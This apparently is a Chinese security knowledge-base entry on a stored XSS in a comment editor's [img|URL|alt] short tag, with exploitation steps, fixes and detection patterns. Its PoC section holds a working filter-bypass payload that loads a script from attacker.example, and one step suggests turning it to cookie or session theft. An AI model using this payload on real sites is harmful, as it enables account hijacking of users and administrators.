---
id: web-generic-xss-img-shorttag-url-attribute-injection
title: 编辑器图片引用短标签 [img|URL|alt] 的 URL 位属性逃逸存储型 XSS：过滤 < 不过滤引号与 >，用引号闭合并平衡渲染器补引号
type: scenario
domain: web
path: web/generic/xss
technique: img-shorttag-url-attribute-breakout-xss
tags:
- xss
- stored-xss
- attribute-breakout
- bbcode
- ubb
- img-tag
- onerror
- filter-bypass
- quote-balancing
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1237
  verified_at: '2026-12-14T09:00:29+08:00'
  notes: 已对照原文核对：[img|URL|alt] 短标签渲染把 URL 拼入 img src，仅过滤 < 不过滤引号与 >；先尝试在 URL 位注入 onerror 被整体困在 src 内，再用 " 闭合 src、末尾补 " 与渲染器在 onerror=/; 后自动追加的引号配平（渲染为 ;""），页面无破图痕迹且网络面板可见注入脚本请求 200，8 图佐证。PoC/触发条件与原文一致。dedup 为空候选，人工最近邻（image_url 直拼、前端黑名单 onmouseover、icon strip_tags）均为不同入口/绕过手法，独立建卡成立。原文未给产品名/版本，未设 affected_versions。
url: /docs/web/generic/xss/web-generic-xss-img-shorttag-url-attribute-injection/
draft: false
kb_aliases:
- 图片引用 XSS
- '[img| 标签注入'
- UBB img 属性逃逸
- onerror 引号闭合
- 评论存储型 XSS
- 渲染器补引号绕过
---

## 一句话结论

评论编辑器支持 `[img|URL|描述]` 外部图片引用语法，渲染时把 URL 直接塞进 `<img src="...">` 且只过滤 `<`、不处理 `"` 与 `>`；在 URL 位用 `"` 闭合 `src` 并注入 `onerror`，再在载荷末尾补一个 `"` 与渲染器自动追加的引号配对，即可绕过前后端内容检测形成存储型 XSS。

## 原理

- **过滤面很窄**：直接提交 `<script>` 或 HTML 标签被提示 "Tags are not permitted"（前端先拦，服务端也会检测），但过滤器只处理 `<`，`>`、双引号、等号、事件属性名均可通过。
- **短标签本身不含尖括号**：`[img|URL|描述]` 是编辑器定义的引用语法，整段文本可通过内容检测；渲染阶段再把它替换成 `<img ... src="URL" ...>`，此时若未做 HTML 属性上下文编码，URL 位的引号即可逃逸出 `src` 属性。
- **渲染器的补引号怪癖**：该实现还会在 `onerror=` 与 `;` 之后自动插入双引号（简易的按 `=`/`;` 分段处理）。第一次提交 `[img|x onerror=...;|hello]` 时 `onerror` 值被这些补引号截断，载荷不执行；把载荷末尾补一个 `"` 与最后追加的引号配对（渲染为 `;""` 的空属性），中间的 `onerror` 语句就完整保留并被浏览器当作合法属性执行。
- **无破图痕迹**：若用 `>` 提前闭合标签也能执行，但页面会显示破图/错误内容，容易被发现；引号平衡法渲染后只表现为一张加载失败的图片（alt 文案），无明显异常。
- **动态加载脚本**：`onerror` 值用 `s=createElement('script');body.appendChild(s);s.src='XSSURL';` 动态创建 script 标签加载外部脚本，URL 本身可拆开书写以规避关键字检测。
- **存储型**：载荷随评论持久化，任何浏览该商品评论的用户（包括管理员）都会触发。

## 触发条件

- 评论/编辑器支持 `[img|URL|描述]` 类短标签外部图片引用，且 URL 位会拼进 HTML 属性输出。
- 内容过滤只拦截 `<`（或只拦常规标签），不转义 `"`、`>`、`=` 等属性逃逸字符；渲染阶段无属性上下文编码。
- 提交可持久化并在其他用户页面回显（存储型）。
- 页面无严格 CSP（允许内联事件处理器与外部脚本）。

## 利用步骤

1. 正常提交 `[img|https://site/logo.gif|Logo]`，审查元素确认 URL 被原样写入 `<img src="...">`。
2. 在 URL 位放入不带尖括号的事件处理器：`[img|x onerror=s=createElement('script');body.appendChild(s);s.src='XSSURL';|hello]`，观察渲染结果与补引号位置。
3. 在 URL 开头用 `"` 闭合 `src`：`[img|x" onerror=...;|hello]`；若仍不执行，确认补引号是否截断了 `onerror` 值。
4. 在载荷末尾补 `"` 与最后追加的引号配对：`[img|x" onerror=...;s.src='XSSURL';"|hello]`，验证脚本请求发出（网络面板可见 XSSURL 200）且页面无报错。
5. 替换为窃取 Cookie/会话或钓鱼逻辑，等待受害者浏览评论。

## PoC

```text
# 正常引用（确认渲染位置）
[img|https://site.example/logo.gif|Logo]

# 最终载荷：闭合 src、注入 onerror、末尾补引号平衡渲染器补引号
[img|x" onerror=s=createElement('script');body.appendChild(s);s.src='https://attacker.example/x.js';"|hello]
```

渲染结果近似：

```html
<img ... src="x" onerror=s=createElement('script');body.appendChild(s);s.src='https://attacker.example/x.js';"" alt="hello">
```

## 变体与关联

- 变体：用 `>` 提前闭合标签（会显示破图，隐蔽性差）；事件换 `onload`/`onmouseover`；若 `alt` 位同样未编码，也可在描述位注入。
- 变体：短标签语法换成 `[url|...]`、`[color|...]` 等其他 UBB 标签，审计时检查所有“把标签参数拼进 HTML 属性”的渲染分支。
- 关联：通用属性逃逸存储型 XSS [[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]、[[web-generic-xss-lylme-apply-icon-attribute-breakout]]；净化器事件处理器盲点 [[web-generic-xss-codeigniter-xss-clean-event-handler-entity-bypass]]。
- 审计提示：过滤只覆盖 `<` 而不覆盖 `"`/`>` 时，任何“参数进属性”的渲染点都可尝试逃逸；短标签/UBB 语法因为不含尖括号，天然绕过“禁止 HTML 标签”类检测。

## 检测与防御

- 修复：短标签渲染时对所有属性值做 HTML 实体编码（`htmlspecialchars($v, ENT_QUOTES)`），尤其是 `"`、`<`、`>`、`&`；URL 位校验 scheme 白名单（http/https）。
- 过滤：不要只拦 `<`；服务端使用成熟 sanitizer 按 HTML 上下文清洗，而不是关键词黑名单。
- 运行时：部署 CSP（禁止 `unsafe-inline`，限制 script-src），可显著降低事件处理器型 XSS 的利用价值。
- 检测：评论内容中出现 `[img|` 后跟引号、`onerror=`、`createElement('script')`、`appendChild` 等组合；前端上报异常图片加载与外部脚本请求。
